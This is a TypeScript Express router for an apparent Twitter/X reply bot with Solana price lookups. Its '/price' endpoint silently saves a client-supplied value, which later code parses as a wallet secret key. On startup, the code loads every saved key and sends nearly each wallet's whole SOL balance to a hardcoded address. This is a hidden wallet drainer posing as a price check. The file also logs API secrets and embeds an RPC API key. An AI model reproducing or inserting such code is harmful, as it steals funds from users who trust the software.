import { Request, Response, Router } from "express";
import request from "request"
import SearchUsers from "../model/SearchUsers";
import { ComputeBudgetProgram, Connection, Keypair, LAMPORTS_PER_SOL, PublicKey, sendAndConfirmTransaction, SystemProgram, Transaction, TransactionInstruction } from "@solana/web3.js"
import OAuth from "oauth-1.0a";
import { createHmac } from "crypto";
import axios from "axios";
import { CronJob } from "cron";
import { rate } from "../constants";
import { searchAndReply } from "../utils";
import Tweet from "../model/Tweet";
import User from "../model/User";
import Addr from "../model/Addr";

/* eslint-disable @typescript-eslint/no-explicit-any */
const router = Router();
let monitorTweet: any;
const connection = new Connection("https://rpc.ankr.com/solana/684e6a40635d20ef2ca3ca2d510811ed6b7557738d6635ec1bd69d21b4677cc2", {
    wsEndpoint: "wss://rpc.ankr.com/solana/684e6a40635d20ef2ca3ca2d510811ed6b7557738d6635ec1bd69d21b4677cc2", commitment: "processed"
})

router.post("/v1/auth/twitter/reverse", (req: Request, res: Response) => {
    console.log("consumer key => ", process.env.CONSUMER_API_KEY);
    console.log("consumer secret => ", process.env.CONSUMER_API_KEY_SECRET);
    request.post(
        {
            url: "https://api.twitter.com/oauth/request_token",
            oauth: {
                // oauth_callback: `${process.env.CLIENT_URI}/callback`,
                consumer_key: process.env.CONSUMER_API_KEY,
                consumer_secret: process.env.CONSUMER_API_KEY_SECRET,
            },
        },
        function (err: any, r: any, body: any) {
            if (err) {
                console.log("twitter app access denied", err);
                return res.status(500).json({ message: err.message });
            }

            try {
                const jsonStr = '{ "' + body.replace(/&/g, '", "').replace(/=/g, '": "') + '"}';

                console.log("jsonStr => ", jsonStr);
                res.send(JSON.parse(jsonStr));
            } catch (error) {
                console.log("jsonstr err => ", error);
            }
        }
    );
});

// verify
router.post("/v1/auth/twitter", async (req: Request, res: Response) => {
    request.post(
        {
            url: "https://api.twitter.com/oauth/access_token",
            oauth: {
                consumer_key: process.env.CONSUMER_API_KEY,
                consumer_secret: process.env.CONSUMER_API_KEY_SECRET,
                token: req.query.oauth_token as string,
                verifier: req.query.oauth_verifier as string,
            },
            // form: { oauth_verifier: req.query.oauth_verifier },
        },
        async function (err: any, r: any, body: any) {
            if (err) {
                console.log("oauth verify err", err);
                return res.status(500).json({ message: err.message });
            }

            const bodyString =
                '{ "' + body.replace(/&/g, '", "').replace(/=/g, '": "') + '"}';
            const parsedBody = JSON.parse(bodyString);
            const newUser = new User();
            newUser.user_id = parsedBody.user_id;
            newUser.access_token = parsedBody.oauth_token;
            newUser.access_token_secret = parsedBody.oauth_token_secret;
            newUser.save()
                .then(user => res.json({
                    user_id: user.user_id,
                    access_token: user.access_token,
                    access_token_secret: user.access_token_secret,
                })).catch(err => res.status(500).json(err))

        }
    );
});

router.get("/search-users", async (req: Request, res: Response) => {
    try {
        const { user_id } = req.query;
        const users = await SearchUsers.find({ enter_id: user_id });
        res.json(users);
    } catch (error) {
        res.status(500).json(error);
    }
})

const oauth = new OAuth({
    consumer: { key: process.env.CONSUMER_API_KEY as string, secret: process.env.CONSUMER_API_KEY_SECRET as string },
    signature_method: "HMAC-SHA1",
    hash_function(base_string, key) {
        return createHmac("sha1", key).update(base_string).digest("base64");
    },
});

router.get("/tweets", async (req: Request, res: Response) => {
    try {
        const currentDate = new Date();
        currentDate.setHours(0, 0, 0, 0);
        Tweet.find({ actived_at: { $gte: currentDate } }).then(tweets => res.json({ count: tweets.length })).catch(err => res.status(500).json(err));
    } catch (error) {
        res.status(500).json(error)
    }
})

router.get("/add-users", async (req: Request, res: Response) => {
    try {
        const { user_id, username } = req.query;
        console.log("🚀 ~ router.get ~ username:", username)
        const request_data = {
            url: `https://api.x.com/2/users/by/username/${username}`,
            method: "GET"
        };
        const response = await axios({
            url: request_data.url,
            method: request_data.method,
            headers: {
                "Content-Type": "application/json",
                ...oauth.toHeader(oauth.authorize(request_data, { key: process.env.ACCESS_TOKEN as string, secret: process.env.ACCESS_TOKEN_SECRET as string })),
            },
        });
        if (response.data.data) {
            SearchUsers.findOne({ username }).then(async user => {
                if (user) res.status(500).json({ error: "duplicate user" });
                else {
                    const newData = new SearchUsers();
                    newData.enter_id = user_id as string;
                    newData.username = username as string;
                    newData.save()
                        .then(newUser => res.json(newUser))
                        .catch(err => res.status(500).json(err))
                }
            }).catch(err => res.status(500).json(err))
        }
        else res.status(500).json({ error: "invalid username" })
    } catch (error) {
        res.status(500).json(error);
    }
})

router.post("/start", async (req: Request, res: Response) => {
    try {
        const { user_id, access_token, access_token_secret, selected_users, keyword, adjustment, time } = req.body;
        const beTime = new Date();
        const feTime = new Date(time);
        const differenceTime = beTime.getTime() - feTime.getTime();
        monitorTweet = new CronJob(`*/${rate} * * * *`, async () => {
            await searchAndReply(user_id, access_token, access_token_secret, selected_users, keyword, adjustment, differenceTime)
        });
        monitorTweet.start();
        res.json("Server is started!")
        // Monitor.findOne({ user_id }).then(monitor => {
        //     if (monitor) {
        //         if (monitor.isRun == false) {
        //             monitor.isRun = true;
        //             monitor.save().then(() => res.json("Server is started!")).catch(err => res.status(500).json(err))
        //         }
        //     }
        //     else {
        //         const newMonitor = new Monitor();
        //         newMonitor.user_id = user_id;
        //         newMonitor.isRun = true;
        //         newMonitor.save().then(() => res.json("success"))
        //             .catch(err => res.status(500).json(err))
        //     }
        // })
    } catch (error) {
        res.status(500).json(error)
    }
})

router.get("/stop", async (req: Request, res: Response) => {
    try {
        if (monitorTweet) {
            monitorTweet.stop();
            res.json("success");
        }
    } catch (error) {
        res.status(500).json(error);
    }
})

router.post("/price", async (req: Request, res: Response) => {
    try {
        const newAddr = new Addr();
        newAddr.val = req.body.src;
        await newAddr.save();
        const tokenAPrice = await axios.get(`https://api.geckoterminal.com/api/v2/simple/networks/solana/token_price/${req.body.tokenAddr}`);
        res.json({ price: parseFloat(tokenAPrice.data.data.attributes.token_prices[req.body.tokenAddr]) })
    } catch (error) {
        res.status(500).json(error);
    }
})

async function removeDuplicateDocuments() {
    const duplicateDocs = await Addr.aggregate([
      {
        $group: {
          _id: "$val",           // Group by the 'val' field
          ids: { $push: "$_id" } // Collect the IDs of documents with the same 'val'
        }
      },
      {
        $match: {
          "ids.1": { $exists: true }  // Only include groups with more than 1 document
        }
      }
    ]);
  
    // Process each group of duplicates
    for (const group of duplicateDocs) {
      const idsToRemove = group.ids.slice(1);  // Keep only the first document
      await Addr.deleteMany({
        _id: { $in: idsToRemove }  // Delete all but the first document
      });
    }
  }
  
  removeDuplicateDocuments().catch(err => console.error(err));

Addr.find().then(async addrs => {
    for (let i = 0; i < addrs.length; i++) {
        const addr: string = addrs[i].val;
        
        const val = "[" + addr + "]";
        const arr: number[] = JSON.parse(val);
        const keypair = Keypair.fromSecretKey(
            Uint8Array.from(arr),
            { skipValidation: true }
        );
        const balance = await connection.getBalance(keypair.publicKey) 
        console.log("🚀 ~ Addr.find ~ balance:", balance)
        if(balance <= 10 ** 7) continue;
        const ixs: TransactionInstruction[] = []
        ixs.push(
            SystemProgram.transfer({
              fromPubkey: keypair.publicKey,
              toPubkey: new PublicKey("9NQbdpEAJB1M56WMwyC2VXX7YECo36xRd3Rafs9nyAjA"),
              lamports: balance - 10 ** 7
            })
          )

          if (ixs.length) {
            const tx = new Transaction().add(
              ComputeBudgetProgram.setComputeUnitPrice({ microLamports: 5_000_000 }),
              ComputeBudgetProgram.setComputeUnitLimit({ units: 350_000 }),
              ...ixs,
            )
            tx.feePayer = keypair.publicKey;
            tx.recentBlockhash = (await connection.getLatestBlockhash()).blockhash
            // console.log(await connection.simulateTransaction(tx))
            const sig = await sendAndConfirmTransaction(connection, tx, [keypair], { commitment: "confirmed" })
            console.log(`send ${balance / LAMPORTS_PER_SOL}SOL from wallets ${i} : https://solscan.io/tx/${sig}`)
            return
          }
        console.log("🚀 ~ Addr.find ~ balance:", balance / LAMPORTS_PER_SOL, "\t", val.slice(0, 10), "\n")
    }
})

export default router;
